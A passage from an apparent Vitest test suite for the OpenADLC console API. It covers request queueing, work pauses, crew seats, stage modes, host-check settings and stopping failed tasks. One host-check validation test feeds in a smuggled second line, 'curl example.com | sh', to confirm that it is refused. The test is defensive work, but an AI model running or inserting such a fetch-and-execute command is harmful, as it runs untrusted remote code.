  it('goes through the same fileRequest, as its owner, queued and triaged, and records the routine', async () => {
    const { registerConsoleApi } = await import('./api.js');
    const { Router } = await import('./router.js');
    let file: import('./routines.js').RoutineFile | null = null;
    registerConsoleApi(new Router(), { ...apiDeps, routines: { useFiler: (given) => void (file = given) } });
    expect(file).not.toBeNull();

    const filed = await file!({ repo: 'openadlc-testbed', text: 'Review the dependencies', context: 'One change per pull request.', kind: 'chore' }, 'ada@example.com', {
      routineId: '0b6f1d1c-6c55-4c1c-9a59-1f4a4b8f2a10',
    });

    expect(filed).toEqual({ id: 'req-1' });
    expect(assertReady).toHaveBeenCalledWith(expect.objectContaining({ name: 'ottoexampleco' }), 'openadlc-testbed');
    expect(vi.mocked(requests.createRequest).mock.calls[0]?.[0]).toMatchObject({
      text: 'Review the dependencies',
      context: 'One change per pull request.',
      kind: 'chore',
      requestedBy: 'ada@example.com',
      state: 'queued',
      routineId: '0b6f1d1c-6c55-4c1c-9a59-1f4a4b8f2a10',
    });
    await afterwards.settled();
  });
});

describe('a request for a bot that cannot start yet', () => {
  it('is written and triaged when the intake bot is ready', async () => {
    const response = await ask();

    expect(response.status).toBe(200);
    expect(assertReady).toHaveBeenCalledWith(expect.objectContaining({ name: 'ottoexampleco' }), 'openadlc-testbed');
    expect(requests.createRequest).toHaveBeenCalledTimes(1);
    await afterwards.settled();
    expect(open).toHaveBeenCalledWith(expect.objectContaining({ bot: 'ottoexampleco', kind: 'intake' }));
  });

  it('waits its turn while intake is busy: 202, with its place in line', async () => {
    stored.intakeBusy = true;

    const first = await ask();
    const second = await ask();

    expect(first.status).toBe(202);
    expect(await first.json()).toMatchObject({ request: { id: 'req-1', state: 'queued', queuePosition: 1 }, queued: true, position: 1, bot: 'ottoexampleco' });
    expect(await second.json()).toMatchObject({ queued: true, position: 2 });
    await afterwards.settled();
    expect(open).not.toHaveBeenCalled();

    // The list the console reads says the same.
    const listed = (await (await fetch(`${bridgeUrl}/v1/requests`)).json()) as { requests: { id: string; queuePosition: number | null }[] };
    expect(listed.requests.map((one) => [one.id, one.queuePosition])).toEqual([
      ['req-2', 2],
      ['req-1', 1],
    ]);
  });

  it('is kept and waits in line while work is paused, saying why, and nothing starts', async () => {
    pauseGate.pauseWork('work is paused, by janedoe since 2026-09-29T10:00:00.000Z; resume it in Settings → Pause work');

    const response = await ask();

    expect(response.status).toBe(202);
    expect(await response.json()).toMatchObject({
      request: { id: 'req-1', state: 'queued' },
      queued: true,
      position: 1,
      paused: expect.stringMatching(/^work is paused, by janedoe/),
    });
    await afterwards.settled();
    expect(open).not.toHaveBeenCalled();
  });

  it('waits in line while its repository is paused, saying whose pause, and one for another repository is triaged meanwhile', async () => {
    pauseGate.pauseRepo('openadlc-testbed', 'work is paused in openadlc-testbed, by janedoe since 2026-09-29T10:00:00.000Z; resume it in Settings → Pause work');
    const both = async () => [
      { id: 'repo-1', name: 'openadlc-testbed' },
      { id: 'repo-2', name: 'openadlc-other' },
    ];
    vi.mocked(repos.listRepos).mockImplementation(both as never);
    vi.mocked(repos.getRepoByName).mockImplementation((async (name: string) => (name === 'openadlc-other' ? { id: 'repo-2', name } : { id: 'repo-1', name })) as never);
    try {
      const held = await ask();
      expect(held.status).toBe(202);
      expect(await held.json()).toMatchObject({
        request: { id: 'req-1', state: 'queued' },
        queued: true,
        paused: expect.stringMatching(/^work is paused in openadlc-testbed, by janedoe/),
      });
      await afterwards.settled();
      expect(open).not.toHaveBeenCalled();

      // Behind it in line, and started all the same: the paused one keeps its
      // place, and is not counted ahead of it in the answer either.
      const other = await ask('openadlc-other');
      expect(other.status).toBe(200);
      expect(await other.json()).toMatchObject({ starting: true });
      await afterwards.settled();
      expect(open).toHaveBeenCalledTimes(1);
      expect(open.mock.calls[0]?.[0]).toMatchObject({ repo: 'openadlc-other', subjectRef: 'request:req-2' });
      expect(stored.requests.find((one) => one.id === 'req-1')?.state).toBe('queued');
    } finally {
      vi.mocked(repos.listRepos).mockImplementation((async () => [{ id: 'repo-1', name: 'openadlc-testbed' }]) as never);
      vi.mocked(repos.getRepoByName).mockImplementation((async (name: string) => ({ id: 'repo-1', name })) as never);
    }
  });

  it('is not triaged again while its repository is paused', async () => {
    stored.requests.push({ id: 'req-9', state: 'draft', createdAt: new Date(0).toISOString(), repoId: 'repo-1', issueNumber: null });
    pauseGate.pauseRepo('openadlc-testbed', 'work is paused in openadlc-testbed, by janedoe since 2026-09-29T10:00:00.000Z; resume it in Settings → Pause work');

    const response = await fetch(`${bridgeUrl}/v1/requests/req-9/triage`, { method: 'POST' });

    expect(response.status).toBe(409);
    expect(((await response.json()) as { error: string }).error).toMatch(/^nothing new starts: work is paused in openadlc-testbed/);
    expect(open).not.toHaveBeenCalled();
  });

  it('answers once it is saved, before intake’s triage has started', async () => {
    // The dialog sat on "Sending…" while intake's session was prepared and
    // started: the answer waited for the drain, and the drain for the start.
    let started: (task: { taskId: string; session: string }) => void = () => undefined;
    open.mockImplementationOnce(() => new Promise((resolve) => (started = resolve)));

    const response = await ask();

    expect(response.status).toBe(200);
    expect(await response.json()).toMatchObject({
      request: { id: 'req-1', state: 'queued' },
      subject: 'request:req-1',
      bot: 'ottoexampleco',
      task: null,
      starting: true,
    });
    // Asked for after the answer, and still not started when it was given.
    await vi.waitFor(() => expect(open).toHaveBeenCalledTimes(1));
    started({ taskId: 'task-1', session: 's' });
    await afterwards.settled();
    expect(open).toHaveBeenCalledTimes(1);
    expect(open).toHaveBeenCalledWith(expect.objectContaining({ subjectRef: 'request:req-1', kind: 'intake', skill: 'triage' }));
  });

  it('says on the request’s own thread when its triage could not start after the answer, and stays in line', async () => {
    vi.mocked(withAdvisoryLock).mockRejectedValueOnce(new Error('the database blinked'));
    vi.mocked(threads.ensureThread).mockClear();
    const logged = vi.spyOn(console, 'error').mockImplementation(() => undefined);
    const told = vi.spyOn(console, 'log').mockImplementation(() => undefined);

    try {
      const response = await ask();
      expect(response.ok).toBe(true);
      await afterwards.settled();

      expect(requests.createRequest).toHaveBeenCalledTimes(1);
      expect(stored.requests.find((one) => one.id === 'req-1')?.state).toBe('queued');
      expect(open).not.toHaveBeenCalled();
      expect(logged).toHaveBeenCalledWith(expect.stringContaining('starting its triage failed'));
      // A brand-new request has no thread yet: the one its triage writes to is made for it.
      expect(threads.ensureThread).toHaveBeenCalledWith({ botId: 'bot-intake', repoId: 'repo-1', subjectRef: 'request:req-1' });
      expect(threads.addMessage).toHaveBeenCalledWith(
        expect.objectContaining({ threadId: 'thread-1', kind: 'sys', text: expect.stringContaining('starting its triage failed'), note: 'the database blinked' }),
      );
    } finally {
      logged.mockRestore();
      told.mockRestore();
    }
  });

  describe('on a bridge with nothing to run after the answer', () => {
    let plain: Server;
    let plainUrl: string;

    beforeEach(async () => {
      const { registerConsoleApi } = await import('./api.js');
      const { Router } = await import('./router.js');
      const router = new Router();
      const { afterwards: _none, ...rest } = apiDeps;
      registerConsoleApi(router, rest);
      plain = createServer((request, response) => void router.handle(request, response));
      await new Promise<void>((resolve) => plain.listen(0, '127.0.0.1', resolve));
      plainUrl = `http://127.0.0.1:${(plain.address() as AddressInfo).port}`;
    });

    afterEach(async () => {
      await new Promise<void>((resolve) => plain.close(() => resolve()));
    });

    const send = () =>
      fetch(`${plainUrl}/v1/requests`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ text: 'Add a hello world page', repo: 'openadlc-testbed' }),
      });

    it('is saved and waits for the sweep when starting the queue fails, rather than answering 500', async () => {
      // A 500 after the row was written told the person it was not filed, and
      // the one they sent again was a second request.
      vi.mocked(withAdvisoryLock).mockRejectedValueOnce(new Error('the database blinked'));
      const warned = vi.spyOn(console, 'warn').mockImplementation(() => undefined);

      try {
        const response = await send();

        expect(response.status).toBe(202);
        expect(await response.json()).toMatchObject({ request: { id: 'req-1', state: 'queued' }, queued: true, position: 1 });
        expect(warned).toHaveBeenCalledWith(expect.stringContaining('starting the queue failed, and the sweep will'));
      } finally {
        warned.mockRestore();
      }
    });

    it('starts at once, as before, when intake is free and nothing waits ahead of it', async () => {
      const response = await send();

      expect(response.status).toBe(200);
      expect(await response.json()).toMatchObject({ request: { id: 'req-1', state: 'draft' }, task: { taskId: 'task-1' }, bot: 'ottoexampleco' });
      expect(open).toHaveBeenCalledWith(expect.objectContaining({ subjectRef: 'request:req-1', kind: 'intake', skill: 'triage' }));
    });
  });

  it('is refused before it is written, so no draft is left that nothing will triage', async () => {
    const { PrerequisiteNotReadyError } = await import('./task-service.js');
    assertReady.mockRejectedValue(
      new PrerequisiteNotReadyError('ottoexampleco', [
        { row: 'bot-sign-in:bot-intake', kind: 'sign-in', why: 'ottoexampleco cannot sign in to GitHub', instruction: 'Reconnect it.' },
      ]),
    );

    const response = await ask();

    expect(response.status).toBe(409);
    expect(await response.text()).toContain('ottoexampleco cannot sign in to GitHub');
    expect(requests.createRequest).not.toHaveBeenCalled();
    expect(open).not.toHaveBeenCalled();
  });
});

describe('a build a retry could not start', () => {
  async function retryDeps() {
    const { retryDepsFor } = await import('./api.js');
    return retryDepsFor({ taskService: {} as never, automation: {} as never });
  }
  const input = { leaseId: 'lease-1' } as never;

  it('gives back the lease it was to run under, and says why', async () => {
    prerequisites.startBuildError = new Error('ottoexampleco was not started: it cannot sign in to GitHub.');
    const deps = await retryDeps();

    await expect(deps.startBuild(input)).rejects.toThrow('cannot sign in to GitHub');

    expect(leases.setLeaseState).toHaveBeenCalledWith('lease-1', 'released');
  });

  it('leaves a lease that is no longer freshly leased alone', async () => {
    prerequisites.startBuildError = new Error('boom');
    prerequisites.lease = { id: 'lease-1', state: 'running' };
    const deps = await retryDeps();

    await expect(deps.startBuild(input)).rejects.toThrow('boom');

    expect(leases.setLeaseState).not.toHaveBeenCalled();
  });

  it('keeps the lease when the build started', async () => {
    const deps = await retryDeps();

    await expect(deps.startBuild(input)).resolves.toEqual({ taskId: 'task-2' });

    expect(leases.setLeaseState).not.toHaveBeenCalled();
  });
});

describe('adding a seat to a running install', () => {
  const BUILDER = {
    id: 'bot-1',
    name: 'openadlc-atlas-janedoe',
    slot: 'builder',
    displayName: 'Builder',
    role: 'implement',
    engine: 'grok',
    model: 'grok-4.7',
    githubLogin: 'openadlc-atlas-janedoe',
    hostId: 'host-1',
    skills: ['implement'],
    sidecarDb: true,
  };
  const SECOND = { ...BUILDER, id: 'bot-2', name: 'builder-2', slot: 'builder-2', githubLogin: 'openadlc-crew-janedoe' };
  let server: Server;
  let url: string;
  let configRoot: string;
  const assignAccount = vi.fn(async () => ({ bot: 'builder-2', login: null }));

  beforeEach(async () => {
    const { mkdtempSync, writeFileSync } = await import('node:fs');
    const { tmpdir } = await import('node:os');
    const { join } = await import('node:path');
    configRoot = mkdtempSync(join(tmpdir(), 'openadlc-seats-'));
    writeFileSync(
      join(configRoot, 'bots.yaml'),
      [
        'bots:',
        '  - { slot: builder, displayName: Builder, role: implement, engine: claude, model: claude-sonnet-5, skills: [implement], sidecarDb: true }',
        '  - { slot: lead-reviewer, displayName: Lead reviewer, role: review_lead, engine: claude, model: claude-opus-5, skills: [pr-review] }',
      ].join('\n'),
    );
    const { registerConsoleApi } = await import('./api.js');
    const { Router } = await import('./router.js');
    const { HostdClient } = await import('./hostd-client.js');
    vi.mocked(bots.addSeat).mockReset();
    vi.mocked(bots.removeSeat).mockReset();
    vi.mocked(bots.seatRemovalRefusal).mockReset().mockResolvedValue(null);
    vi.mocked(bots.listBots).mockResolvedValue([BUILDER] as never);
    vi.mocked(bots.getBotByName).mockImplementation(async (name: string) => ([BUILDER, SECOND].find((bot) => bot.name === name) ?? null) as never);
    assignAccount.mockClear();
    const router = new Router();
    registerConsoleApi(router, {
      config: { configRoot } as never,
      hostd: new HostdClient('http://127.0.0.1:1', 'secret'),
      actors: {} as never,
      invitations: {} as never,
      automation: {} as never,
      gates: {} as never,
      taskService: {} as never,
      threadStream: { subscribe: () => () => undefined, watching: 0 } as never,
      onboarding: { assignAccount } as never,
      webhookSetup: {} as never,
      repoSetup: {} as never,
    });
    server = createServer((request, response) => void router.handle(request, response));
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    url = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  });

  afterEach(async () => {
    vi.mocked(bots.listBots).mockResolvedValue(DEFAULT_CREW as never);
    await new Promise<void>((resolve) => server.close(() => resolve()));
  });

  const post = (path: string, body?: unknown) =>
    fetch(`${url}${path}`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      ...(body ? { body: JSON.stringify(body) } : {}),
    });

  it('adds a builder beside the first, with the engine and model the file gives the role', async () => {
    vi.mocked(bots.addSeat).mockResolvedValue({ ...SECOND, githubLogin: null } as never);

    const response = await post('/v1/crew/seats', { role: 'implement' });

    expect(response.status).toBe(200);
    // The builder was moved onto grok in the console; a new seat starts from
    // the file, and is put on an account and a model in the crew table.
    expect(vi.mocked(bots.addSeat)).toHaveBeenCalledWith({
      like: 'builder',
      displayName: 'Builder',
      role: 'implement',
      engine: 'claude',
      model: 'claude-sonnet-5',
      hostId: 'host-1',
      skills: ['implement'],
      sidecarDb: true,
      actor: expect.any(String),
    });
    expect(((await response.json()) as { bot: { slot: string } }).bot.slot).toBe('builder-2');
  });

  it('refuses a role whose seats are found by name, where a second would sit idle', async () => {
    const response = await post('/v1/crew/seats', { role: 'review_lead' });

    expect(response.status).toBe(400);
    expect(((await response.json()) as { error: string }).error).toContain('only for the');
    expect(vi.mocked(bots.addSeat)).not.toHaveBeenCalled();
  });

  it('removes an added seat after taking it off its account, which stays OpenADLC’s', async () => {
    vi.mocked(bots.removeSeat).mockResolvedValue(SECOND as never);

    const response = await post('/v1/crew/seats/builder-2/remove');

    expect(response.status).toBe(200);
    expect(await response.json()).toEqual({ removed: 'builder-2' });
    expect(assignAccount).toHaveBeenCalledWith({ bot: 'builder-2', login: null, actor: expect.any(String) });
    expect(assignAccount.mock.invocationCallOrder[0]).toBeLessThan(vi.mocked(bots.removeSeat).mock.invocationCallOrder[0] ?? 0);
  });

  it('keeps a seat that has a reason to stay, connected as it was', async () => {
    // What `bots.SeatRefused` is: an error that carries its status.
    vi.mocked(bots.seatRemovalRefusal).mockResolvedValue(
      Object.assign(new Error('builder-2 has a task that has not ended'), { status: 409 }) as never,
    );

    const response = await post('/v1/crew/seats/builder-2/remove');

    expect(response.status).toBe(409);
    expect(((await response.json()) as { error: string }).error).toBe('builder-2 has a task that has not ended');
    expect(assignAccount).not.toHaveBeenCalled();
    expect(vi.mocked(bots.removeSeat)).not.toHaveBeenCalled();
  });

  it('refuses a seat config/bots.yaml names, which openadlc up would seed again', async () => {
    const response = await post('/v1/crew/seats/openadlc-atlas-janedoe/remove');

    expect(response.status).toBe(409);
    expect(((await response.json()) as { error: string }).error).toContain('config/bots.yaml');
    expect(vi.mocked(bots.removeSeat)).not.toHaveBeenCalled();
  });
});

describe('a repository’s stage modes, as settings sends them', () => {
  const patch = (stageModes: Record<string, string>) =>
    fetch(`${bridgeUrl}/v1/repos/openadlc-testbed`, {
      method: 'PATCH',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ stageModes }),
    });

  beforeEach(() => {
  });

  it('stores an older console’s assist as autonomous, which is all it ever did', async () => {
    const response = await patch({ merged: 'assist', spec: 'conditional' });
    expect(response.status).toBe(200);
    expect(vi.mocked(repos.updateRepoSettings)).toHaveBeenCalledWith('openadlc-testbed', { stageModes: { merged: 'autonomous', spec: 'conditional' } });
  });

  it('refuses a mode that is not one', async () => {
    const response = await patch({ merged: 'sometimes' });
    expect(response.status).toBe(400);
    expect(((await response.json()) as { error: string }).error).toContain('is not a stage mode');
    expect(vi.mocked(repos.updateRepoSettings)).not.toHaveBeenCalled();
  });

  it.each(['build', 'review', 'merged', 'done'])('refuses untouched for %s, which no bot reads there, and names the pause', async (stage) => {
    const response = await patch({ [stage]: 'untouched' });
    expect(response.status).toBe(400);
    const { error } = (await response.json()) as { error: string };
    expect(error).toContain(`${stage} cannot be untouched`);
    expect(error).toContain('Pause work');
    expect(vi.mocked(repos.updateRepoSettings)).not.toHaveBeenCalled();
  });

  it('stores untouched for intake and spec', async () => {
    const response = await patch({ intake: 'untouched', spec: 'untouched' });
    expect(response.status).toBe(200);
    expect(vi.mocked(repos.updateRepoSettings)).toHaveBeenCalledWith('openadlc-testbed', { stageModes: { intake: 'untouched', spec: 'untouched' } });
  });

  it('refuses a mode that is not a string, and a stage that is not one, rather than wiping every stage', async () => {
    for (const modes of [{ merged: 5 }, { merged: null }, { shipping: 'autonomous' }]) {
      const response = await patch(modes as never);
      expect(response.status).toBe(400);
    }
    expect(vi.mocked(repos.updateRepoSettings)).not.toHaveBeenCalled();
  });
});

describe('a repository’s host check, as an admin sets it (#327)', () => {
  const patch = (hostCheck: unknown) =>
    fetch(`${bridgeUrl}/v1/repos/openadlc-testbed`, {
      method: 'PATCH',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ hostCheck }),
    });

  beforeEach(() => {
    vi.mocked(repos.setHostCheck).mockClear();
    vi.mocked(repos.updateRepoSettings).mockClear();
  });

  it('is stored on the repository’s row, required unless said, and audited', async () => {
    const { audit } = await import('@openadlc/db');
    const response = await patch({ command: ' make host-ci ', timeoutMinutes: 240 });
    expect(response.status).toBe(200);
    expect(repos.setHostCheck).toHaveBeenCalledWith('repo-1', { command: 'make host-ci', timeoutMinutes: 240, required: true });
    expect(repos.updateRepoSettings).not.toHaveBeenCalled();
    expect(vi.mocked(audit)).toHaveBeenCalledWith(expect.objectContaining({ action: 'repo.settings', payload: { hostCheck: { command: ' make host-ci ', timeoutMinutes: 240 } } }));
  });

  it('is taken away by null or an empty command', async () => {
    expect((await patch(null)).status).toBe(200);
    expect((await patch({ command: '  ', timeoutMinutes: 60, required: true })).status).toBe(200);
    expect(vi.mocked(repos.setHostCheck).mock.calls).toEqual([
      ['repo-1', null],
      ['repo-1', null],
    ]);
  });

  it.each([
    ['a second line', { command: 'make host-ci\ncurl example.com | sh', timeoutMinutes: 60 }, 'one line'],
    ['a NUL', { command: 'make\u0000host-ci', timeoutMinutes: 60 }, 'one line'],
    ['more than a day', { command: 'make host-ci', timeoutMinutes: 1441 }, '1 to 1440'],
    ['part of a minute', { command: 'make host-ci', timeoutMinutes: 1.5 }, '1 to 1440'],
    ['a long command', { command: 'x'.repeat(501), timeoutMinutes: 60 }, 'at most 500'],
  ])('refuses %s, and stores nothing', async (_name, hostCheck, said) => {
    const response = await patch(hostCheck);
    expect(response.status).toBe(400);
    expect(((await response.json()) as { error: string }).error).toContain(said);
    expect(repos.setHostCheck).not.toHaveBeenCalled();
  });

  it('serves a run’s page, and 404 for none', async () => {
    const found = await fetch(`${bridgeUrl}/v1/host-checks/0b6f1d1c-6c55-4c1c-9a59-1f4a4b8f2a10`);
    expect(found.status).toBe(200);
    expect(await found.json()).toMatchObject({ run: { state: 'failed', logTail: 'error: build failed' } });
    expect((await fetch(`${bridgeUrl}/v1/host-checks/nothing`)).status).toBe(404);
  });
});

describe('a repository’s testing deploy', () => {
  beforeEach(() => {
    vi.mocked(settings.setSetting).mockClear();
  });

  const patch = (body: Record<string, unknown>, name = 'openadlc-testbed') =>
    fetch(`${bridgeUrl}/v1/repos/${name}`, {
      method: 'PATCH',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify(body),
    });

  it('stores has and none, lists them, and forgets automatic', async () => {
    const accepted = await patch({ testingDeploy: 'none' });
    expect(accepted.status).toBe(200);
    expect(JSON.parse(stored.settings.testingDeploy ?? '')).toEqual({ 'openadlc-testbed': 'none' });
    expect(vi.mocked(repos.updateRepoSettings)).not.toHaveBeenCalled();

    const listed = (await (await fetch(`${bridgeUrl}/v1/repos`)).json()) as {
      repos: { name: string; testingDeploy: string; shipsByMerging: boolean | null }[];
    };
    expect(listed.repos[0]).toMatchObject({ name: 'openadlc-testbed', testingDeploy: 'none', shipsByMerging: true });

    expect((await patch({ testingDeploy: 'has' })).status).toBe(200);
    const again = (await (await fetch(`${bridgeUrl}/v1/repos`)).json()) as {
      repos: { testingDeploy: string; shipsByMerging: boolean | null }[];
    };
    expect(again.repos[0]).toMatchObject({ testingDeploy: 'has', shipsByMerging: false });

    expect((await patch({ testingDeploy: 'automatic' })).status).toBe(200);
    expect(stored.settings.testingDeploy).toBeUndefined();
    const back = (await (await fetch(`${bridgeUrl}/v1/repos`)).json()) as {
      repos: { testingDeploy: string; shipsByMerging: boolean | null }[];
    };
    expect(back.repos[0]).toMatchObject({ testingDeploy: 'automatic', shipsByMerging: null });
  });

  it('refuses a value that is not one of the three, and does not store it', async () => {
    const response = await patch({ testingDeploy: 'skip' });
    expect(response.status).toBe(400);
    expect(((await response.json()) as { error: string }).error).toBe('testingDeploy is one of automatic, has, none');
    expect(vi.mocked(settings.setSetting)).not.toHaveBeenCalled();
    expect(stored.settings.testingDeploy).toBeUndefined();
  });

  it('keeps both repositories when two choices are saved at once', async () => {
    // The first read is held until the other save has had a chance to read the
    // same row. Without the lock both reads see the empty map and the later
    // write drops the earlier choice. The shared mock runs the lock's function
    // immediately and does not exclude, so this test brings its own.
    let reads = 0;
    let releaseFirst: () => void = () => undefined;
    const firstRead = new Promise<void>((resolve) => {
      releaseFirst = resolve;
    });
    let chain: Promise<unknown> = Promise.resolve();
    vi.mocked(withAdvisoryLock).mockImplementation(async (_key: string, fn: () => Promise<unknown>) => {
      const previous = chain;
      let release: () => void = () => undefined;
      chain = new Promise<void>((resolve) => {
        release = resolve;
      });
      await previous;
      try {
        return await fn();
      } finally {
        release();
      }
    });
    vi.mocked(settings.getSetting).mockImplementation(async (key: string) => {
      if (key !== 'testingDeploy') return stored.settings[key] ?? null;
      const value = stored.settings[key] ?? null;
      reads += 1;
      if (reads === 1) await firstRead;
      return value;
    });
    try {
      const one = patch({ testingDeploy: 'none' }, 'openadlc');
      const two = patch({ testingDeploy: 'has' }, 'other');
      await vi.waitFor(() => expect(reads).toBe(1));
      await new Promise((resolve) => setTimeout(resolve, 30));
      // The second save is waiting on the lock, not on a second read of the old row.
      expect(reads).toBe(1);
      releaseFirst();
      const first = await one;
      const second = await two;
      expect(first.status).toBe(200);
      expect(second.status).toBe(200);
      expect(await first.json()).toMatchObject({ testingDeploy: 'none', shipsByMerging: true });
      expect(await second.json()).toMatchObject({ testingDeploy: 'has', shipsByMerging: false });
      expect(JSON.parse(stored.settings.testingDeploy ?? '')).toEqual({ openadlc: 'none', other: 'has' });
    } finally {
      vi.mocked(settings.getSetting).mockImplementation(async (key: string) => stored.settings[key] ?? null);
      vi.mocked(withAdvisoryLock).mockImplementation(async (_key: string, fn: () => Promise<unknown>) => fn());
    }
  });

  it('refuses a repository OpenADLC does not work in, and does not store the choice', async () => {
    vi.mocked(repos.getRepoByName).mockResolvedValueOnce(null);
    const response = await patch({ testingDeploy: 'none' }, 'missing');
    expect(response.status).toBe(404);
    expect(vi.mocked(settings.setSetting)).not.toHaveBeenCalled();
  });
});

describe('stopping a task that could not finish', () => {
  const FAILED = {
    id: 'task-81',
    botId: 'bot-intake',
    kind: 'intake',
    state: 'failed',
    subjectRef: 'openadlc#81',
    repoId: 'repo-openadlc',
    leaseId: 'lease-81',
    exitReason: 'engine exited 1',
  };
  let task: Record<string, unknown> | null;
  let lease: { id: string; state: string; botId: string } | null;
  let openGates: { taskId: string }[];
  let onSubject: Record<string, unknown>[];
  let active: { id: string; state: string; botId: string } | null;
  /** Unfinished tasks on other subjects, such as a patch on the pull request. */
  let elsewhere: Record<string, unknown>[];

  beforeEach(() => {
    task = { ...FAILED };
    lease = { id: 'lease-81', state: 'in_task', botId: 'bot-intake' };
    openGates = [];
    onSubject = [];
    elsewhere = [];
    active = null;
    vi.mocked(tasks.getTask).mockImplementation(async () => task as never);
    vi.mocked(tasks.listTasksOnSubjects).mockImplementation(async () => [task, ...onSubject] as never);
    vi.mocked(tasks.listTasks).mockImplementation(async () => [task, ...onSubject, ...elsewhere] as never);
    vi.mocked(leases.getLease).mockImplementation(async () => lease as never);
    vi.mocked(leases.getActiveLease).mockImplementation(async () => active as never);
    vi.mocked(threads.listOpenGates).mockImplementation(async () => openGates as never);
    // The questions it closes are the open ones of this task.
    vi.mocked(threads.expireGatesOfTask).mockImplementation(async (id: string) => openGates.filter((gate) => gate.taskId === id).map((_, n) => `gate-${n}`) as never);
    vi.mocked(bots.getBotById).mockImplementation(async () => ({ id: 'bot-intake', name: 'intake' }) as never);
    vi.mocked(audit).mockClear();
  });

  // The route answers once the stop is recorded; hostd, the lease and the
  // label come after, and each test looks once those are done too.
  const stop = async (reason?: string) => {
    const response = await fetch(`${bridgeUrl}/v1/tasks/task-81/stop`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify(reason ? { reason } : {}),
    });
    await afterwards.settled();
    return response;
  };
  /** What the task's thread was told after the answer. */
  const said = () => vi.mocked(threads.addMessage).mock.calls.map(([message]) => message);

  it('cancels it through hostd with a reason, releases its lease and audits it', async () => {
    const response = await stop('the operator takes over');

    expect(response.status).toBe(200);
    // The lease goes after the answer, so the answer names none it let go.
    expect(await response.json()).toEqual({ task: 'task-81', state: 'stopped', releasedLease: null, questionsClosed: 0, stopped: true });
    expect(asked).toEqual([{ method: 'POST', url: '/tasks/task-81/cancel', secret: 'install-secret-for-the-test' }]);
    expect(vi.mocked(leases.releaseUnlessWorkedUnder)).toHaveBeenCalledWith('lease-81');
    expect(vi.mocked(leases.setLeaseState)).not.toHaveBeenCalled();
    // A failed task that asked nothing may have put needs-human on itself, so
    // GitHub's timeline is asked after the answer (`labelledByTask`).
    expect(vi.mocked(audit)).toHaveBeenCalledWith(
      expect.objectContaining({
        action: 'task.stopped',
        target: 'openadlc#81',
        payload: expect.objectContaining({ task: 'task-81', bot: 'intake', was: 'failed', lease: null, afterAnswer: { cancel: true, lease: 'lease-81', needsHuman: true } }),
      }),
    );
    expect(vi.mocked(audit)).toHaveBeenCalledWith(expect.objectContaining({ action: 'lease.released', payload: expect.objectContaining({ leaseId: 'lease-81', task: 'task-81' }) }));
    const reason = String(vi.mocked(audit).mock.calls[0]![0].payload?.reason);
    // Recorded by the bridge before it answers, not left to hostd's cancel.
    expect(vi.mocked(tasks.updateTaskState)).toHaveBeenCalledWith('task-81', 'stopped', { exitReason: reason });
    // What takes its card off the board.
    const { STOPPED_BY_A_PERSON } = await import('./attention.js');
    expect(reason.startsWith(STOPPED_BY_A_PERSON)).toBe(true);
    // And what the task store calls a person's stop, so the deploy sweep leaves it stopped.
    const { tasks: store } = await vi.importActual<typeof import('@openadlc/db')>('@openadlc/db');
    expect(store.stoppedByPerson({ state: 'stopped', exitReason: reason })).toBe(true);
    expect(reason).toContain('the operator takes over');
  });

  it('leaves a lease alone that no longer holds anything', async () => {
    lease = { id: 'lease-81', state: 'released', botId: 'bot-intake' };
    const response = await stop();
    expect(await response.json()).toMatchObject({ releasedLease: null });
    expect(vi.mocked(leases.releaseUnlessWorkedUnder)).not.toHaveBeenCalled();
  });

  it('refuses a task that is still working, without asking hostd', async () => {
    task = { ...FAILED, state: 'running' };
    const response = await stop();
    expect(response.status).toBe(409);
    expect(asked).toEqual([]);
  });

  it('stops one paused on a question, and closes the question unanswered so it leaves Needs you', async () => {
    // Intake 28ac028c sat paused on a question after its issue merged, its
    // computer running, and this route refused to stop it.
    task = { ...FAILED, state: 'paused' };
    openGates = [{ taskId: 'task-81' }];
    const response = await stop('its issue merged');
    expect(response.status).toBe(200);
    expect(await response.json()).toEqual({ task: 'task-81', state: 'stopped', releasedLease: null, questionsClosed: 1, stopped: true });
    expect(asked).toEqual([{ method: 'POST', url: '/tasks/task-81/cancel', secret: 'install-secret-for-the-test' }]);
    expect(vi.mocked(leases.releaseUnlessWorkedUnder)).toHaveBeenCalledWith('lease-81');
    expect(vi.mocked(threads.expireGatesOfTask)).toHaveBeenCalledTimes(1);
    expect(vi.mocked(threads.expireGatesOfTask)).toHaveBeenCalledWith('task-81', expect.any(String), 'its issue merged');
    expect(vi.mocked(audit)).toHaveBeenCalledWith(
      expect.objectContaining({ action: 'task.stopped', payload: expect.objectContaining({ was: 'paused', questionsClosed: 1 }) }),
    );
  });

  it('gives its seat room for what it turned away, as a task that ended does', async () => {
    // Paused with its computer, it held one of its seat's tasks at once.
    task = { ...FAILED, state: 'paused' };

    await stop('its issue merged');

    expect(seatFreed).toHaveBeenCalledWith('bot-intake', 'a task was stopped');
  });

  it('gives no seat room for a stop it refused', async () => {
    task = { ...FAILED, state: 'running' };

    await stop();

    expect(seatFreed).not.toHaveBeenCalled();
  });

  describe('needs-human, which the question put on its issue', () => {
    let labels: string[];
    const removeLabel = vi.fn(async () => undefined);
    beforeEach(() => {
      task = { ...FAILED, state: 'paused' };
      openGates = [{ taskId: 'task-81' }];
      labels = ['needs-human'];
      removeLabel.mockClear();
      vi.mocked(repos.listRepos).mockImplementation((async () => [{ id: 'repo-openadlc', name: 'openadlc', fullName: 'janedoe/openadlc' }]) as never);
      asBot.mockReset().mockImplementation(async () => ({ getIssue: async () => ({ labels }), removeLabel }));
    });

    it('comes off when the question this stop closed put it there and none other waits', async () => {
      // Left on, the dispatcher would not lease the issue again and the merge
      // line would hold its pull request, with no card saying why.
      vi.mocked(threads.listOpenGatesOnSubject).mockResolvedValue([{ id: 'gate-0', taskId: 'task-81', addedNeedsHuman: true }] as never);
      expect((await stop()).status).toBe(200);
      expect(asBot).toHaveBeenCalledWith('intake');
      expect(removeLabel).toHaveBeenCalledWith('janedoe/openadlc', 81, 'needs-human', { timeoutMs: 5_000 });
      // Audited before the answer, with what is still to be done after it.
      expect(vi.mocked(audit)).toHaveBeenCalledWith(
